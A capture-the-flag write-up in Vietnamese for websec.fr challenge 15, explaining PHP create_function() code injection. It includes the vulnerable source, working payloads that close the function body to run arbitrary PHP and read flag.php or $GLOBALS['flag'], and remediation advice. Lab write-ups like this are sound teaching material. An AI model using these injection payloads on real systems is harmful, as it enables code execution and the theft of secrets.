# 🔐 websec.fr — Challenge 15 Write-up

> **Chủ đề:** PHP `create_function()` Code Injection
> **Nền tảng:** [websec.fr](https://websec.fr/)
> **Tác giả write-up:** wduwdu
> **Ngày:** 17/12/2026

---

## 📌 Tóm tắt (TL;DR)

Server dùng **`create_function()`** với **tham số thân hàm (`$code`) do người dùng kiểm soát** (`$_POST['c']`). Bên trong, `create_function()` hoạt động y hệt `eval("function ...(...) { $code }")` → ta có thể **inject code PHP tùy ý** bằng cách đóng thân hàm (`}`) rồi chèn lệnh của mình.

Flag nằm trong `flag.php` (được `include`). Payload đọc flag:

```php
}echo $GLOBALS['flag'];//
```

hoặc đọc nguyên source:

```php
} echo htmlspecialchars(file_get_contents("flag.php"));{
```

---

## 🗺️ Mục lục

1. [Phân tích source code](#1--phân-tích-source-code)
2. [`create_function()` là một `eval()` trá hình](#2--create_function-là-một-eval-trá-hình)
3. [Ý tưởng inject](#3--ý-tưởng-inject)
4. [Khai thác](#4--khai-thác)
5. [Lấy Flag](#5--lấy-flag)
6. [Bài học & Cách phòng chống](#6--bài-học--cách-phòng-chống)

---

## 1. 🧩 Phân tích source code

Source của bài khá ngắn:

```php
include "flag.php";

if (isset($_POST['c']) && !empty($_POST['c'])) {
    $fun = create_function('$flag', $_POST['c']);
    print($success);
    //fun($flag);
    if (isset($_POST['q']) && $_POST['q'] == 'checked') {
        die();
    }
}
```

Nhận xét:
- `include "flag.php"` → flag được nạp vào trang, khả năng nằm trong biến `$flag` (và `$GLOBALS['flag']`).
- `create_function('$flag', $_POST['c'])` → **tham số thứ hai (thân hàm) là input của ta** (`c`). Đây là chỗ khả nghi duy nhất.
- Dòng comment `//fun($flag);` là **gợi ý**: hàm lẽ ra được gọi với `$flag`, nhưng thực tế **không được gọi** → bên trong hàm, `$flag` không có giá trị (chỉ là tên tham số). Ghi nhớ điều này.

---

## 2. ⚠️ `create_function()` là một `eval()` trá hình

Tra `create_function()` trên php.net: tài liệu cảnh báo nó **thực thi như `eval()`** — rất nguy hiểm với dữ liệu người dùng:

![PHP eval() documentation](images/ch15-01-eval-doc.png)

Đào tiếp **php-src** (mã nguồn PHP) của hàm này, thấy nó dựng hàm bằng `eval`:

![create_function internals](images/ch15-02-create-function-src.png)

```php
$name = "__{$namespace}_lambda_{$i}";
eval("function {$name}({$args}) { {$code} }");
return $name;
```

➡️ Tức `create_function($args, $code)` thực chất chạy:

```php
eval("function __lambda_N($flag) { <NỘI DUNG c CỦA TA> }");
```

→ `$code` (input `c`) được **ghép thẳng vào thân hàm rồi `eval`** → **code injection**.

---

## 3. 💡 Ý tưởng inject

Vì `c` nằm giữa `{ ... }` của hàm, ta **phá cấu trúc** để chèn code chạy ngay khi hàm được **định nghĩa** (eval):

```php
}  <code của ta>  {
```

- `}` đầu: **đóng sớm** thân hàm `__lambda_N`.
- `<code của ta>`: chạy ở global scope khi eval.
- `{` cuối: mở một block để "nuốt" dấu `}` cuối cùng của template → PHP vẫn hợp lệ cú pháp.

(Thay `{` cuối bằng `//` để **comment** phần còn lại cũng được.)

---

## 4. 💥 Khai thác

Gửi `POST` với tham số `c` là payload inject.

### Cách 1 — Đọc nguyên source `flag.php`

```php
c = } echo htmlspecialchars(file_get_contents("flag.php"));{
```

- `file_get_contents("flag.php")` đọc source (vì file chưa bị PHP thực thi khi đọc dạng text).
- `htmlspecialchars()` encode `<` `>` để trình duyệt **không diễn giải** thẻ `<?php ... ?>` → ta thấy được nội dung thật của file (gồm biến `$flag`).

### Cách 2 — In thẳng biến flag (dựa trên hint `//fun($flag);`)

```php
c = } echo $GLOBALS['flag']; //
```

- Trong thân hàm, `$flag` là **tham số rỗng** (hàm không được gọi) → không in ra gì.
- Dùng **`$GLOBALS['flag']`** để truy cập biến `$flag` ở **global scope** (nơi `include "flag.php"` đã định nghĩa).
- `//` comment nốt `}` cuối của template.

---

## 5. 🚩 Lấy Flag

Sau khi gửi payload, flag hiện ra trong response:

```text
Flag: ****************
```

> 🎉 Hoàn thành: nhận ra `create_function()` = `eval()`, inject bằng cách đóng thân hàm để thực thi code đọc `flag.php` / `$GLOBALS['flag']`.

---

## 6. 🛡️ Bài học & Cách phòng chống

### Về kỹ thuật khai thác
- `create_function()` (deprecated từ PHP 7.2, bỏ ở PHP 8) là **`eval()` trá hình** — bất kỳ phần nào của `$args`/`$code` do người dùng kiểm soát đều là **code injection**.
- Mẫu inject kinh điển: `} <payload> {` hoặc `} <payload> //` để thoát khỏi thân hàm template.
- Khi biến mục tiêu nằm ngoài scope (tham số hàm rỗng), dùng **`$GLOBALS[...]`** để chạm tới global.
- `htmlspecialchars()` hữu ích khi muốn **xem source PHP** mà không để trình duyệt/PHP diễn giải thẻ.

### Về phía phòng thủ (Remediation)
- **Không bao giờ** đưa input người dùng vào `eval()` / `create_function()` / `assert()` với string. Bỏ hẳn `create_function` (đã deprecated), dùng **closure** (`function() use (...) {}`).
- Nếu cần hành vi động, **allowlist** các thao tác cho phép thay vì thực thi code tùy ý.
- Để secret (`$flag`) ngoài tầm với của code thực thi; phân tách dữ liệu nhạy cảm khỏi logic.

---

<div align="center">

**— Hết write-up —**

*Made with ☕ by wduwdu*

</div>
